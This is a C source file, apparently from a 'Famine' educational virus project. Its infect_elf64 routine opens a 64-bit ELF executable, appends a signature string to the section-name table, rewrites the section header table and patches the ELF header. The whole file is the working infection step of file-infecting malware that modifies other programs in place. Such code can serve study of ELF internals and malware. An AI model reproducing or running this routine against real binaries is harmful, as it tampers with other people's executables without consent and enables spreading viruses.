
#include "includes/famine.h"
#include "includes/lib.h"

#include <linux/elf.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * @name   calculate_align
 * @brief  This function calculate if needed the align
 * @param  number the number we want align
 * @param  align_to the number we want align or number
 * @return The alignement of our param "number"
 */
size_t	calculate_align(size_t number, size_t align_to)
{
	return ((number + align_to - 1) & ~(align_to - 1));
}

static size_t	rewriteHeader(FILE *stream, t_elf64 **info)
{
	size_t	written;

	if (!stream || !*info)
		return (0);
	if (fseek(stream, 0, SEEK_SET) != 0)
		return (0);
	written = fwrite(&(*info)->header, sizeof(char), sizeof(Elf64_Ehdr), stream);
	if (ferror(stream) || written != sizeof(Elf64_Ehdr))
		return (0);
	return (written);
}

static size_t	rewriteshtab(FILE *stream, t_elf64 **info)
{
	size_t		written = 0;
	size_t		entry_size = sizeof(Elf64_Shdr);
	size_t		pad;
	size_t		sht_off;
	long		pos;
	t_ll		*ptr;

	if (!stream || !*info || !(*info)->section_header)
		return (0);
	pos = ftell(stream);
	if (pos < 0)
		return (0);
	sht_off = calculate_align((size_t)pos, 8);
	pad = sht_off - (size_t)pos;
	while (pad > 0)
	{
		if (fputc(0, stream) == EOF)
			return (0);
		pad--;
	}
	(*info)->header.e_shoff = sht_off;
	ptr = (*info)->section_header;
	while (ptr)
	{
		size_t	n = fwrite(ptr->data, sizeof(char), entry_size, stream);

		if (n != entry_size || ferror(stream))
			return (0);
		written += n;
		ptr = ptr->next;
	}
	return (written);
}

static size_t	appendToshstr(FILE *stream, const char *name_to_add, t_elf64 **info)
{
	size_t		add_len;
	size_t		old_size;
	size_t		new_off;
	size_t		readed;
	long		pos;
	unsigned char	*buf;
	t_ll		*ptr;
	Elf64_Shdr	*shstr;

	if (!stream || !name_to_add || !*info)
		return (0);

	// Go to the .shstrtab entry on the secion header table
	ptr = (*info)->section_header;
	for (int i = 0 ; i != (*info)->header.e_shstrndx ; i++)
	{
		if (!ptr)
			return (0);
		ptr = ptr->next;
	}
	if (!ptr || !ptr->data)
		return (0);
	shstr = (Elf64_Shdr *)ptr->data;
	add_len = fn_strlen(name_to_add) + 1;
	old_size = (size_t)shstr->sh_size;
	buf = malloc(old_size + add_len);
	if (!buf)
		return (0);
	if (fseek(stream, (long)shstr->sh_offset, SEEK_SET) != 0)
	{
		free(buf);
		return (0);
	}
	readed = fread(buf, sizeof(char), old_size, stream);
	if (readed != old_size || ferror(stream))
	{
		free(buf);
		return (0);
	}
	memcpy(buf + old_size, name_to_add, add_len);
	if (fseek(stream, 0, SEEK_END) != 0)
	{
		free(buf);
		return (0);
	}
	pos = ftell(stream);
	if (pos < 0)
	{
		free(buf);
		return (0);
	}
	new_off = (size_t)pos;
	if (fwrite(buf, sizeof(char), old_size + add_len, stream) != old_size + add_len
		|| ferror(stream))
	{
		free(buf);
		return (0);
	}
	shstr->sh_offset = new_off;
	shstr->sh_size = old_size + add_len;
	free(buf);
	return (add_len);
}

static bool	init_infection(FILE *stream, t_elf64 **info)
{
	bool	error = false;

	// Read the ELF header
	freadFromBeginning(stream, 0, sizeof((*info)->header), &(*info)->header, &error);
	if (error)
		return (false);

	// Read the ELF section header table
	(*info)->section_header = readHeaderTable(stream, sizeof(Elf64_Shdr), (*info)->header.e_shnum, (*info)->header.e_shoff);
	if (!(*info)->section_header)
		return (false);

	// Read the ELF program header table
	(*info)->program_header = readHeaderTable(stream, sizeof(Elf64_Phdr), (*info)->header.e_phnum, (*info)->header.e_phoff);
	if (!(*info)->program_header)
		return (false);

	return (true);
}

bool	infect_elf64(FILE *stream, t_file *file)
{
	bool	state = true;
	t_elf64	*st = file->info;

	if (!init_infection(stream, &st))
	{
		state = false;
		goto epilogue;
	}
	if (!appendToshstr(stream, SIGNATURE, &st))
	{
		state = false;
		goto epilogue;
	}
	if (!rewriteshtab(stream, &st))
	{
		state = false;
		goto epilogue;
	}
	if (!rewriteHeader(stream, &st))
	{
		state = false;
		goto epilogue;
	}

	epilogue:
		if (st->program_header)
			destroyList(&st->program_header);
		if (st->section_header)
			destroyList(&st->section_header);
		return (state);
}
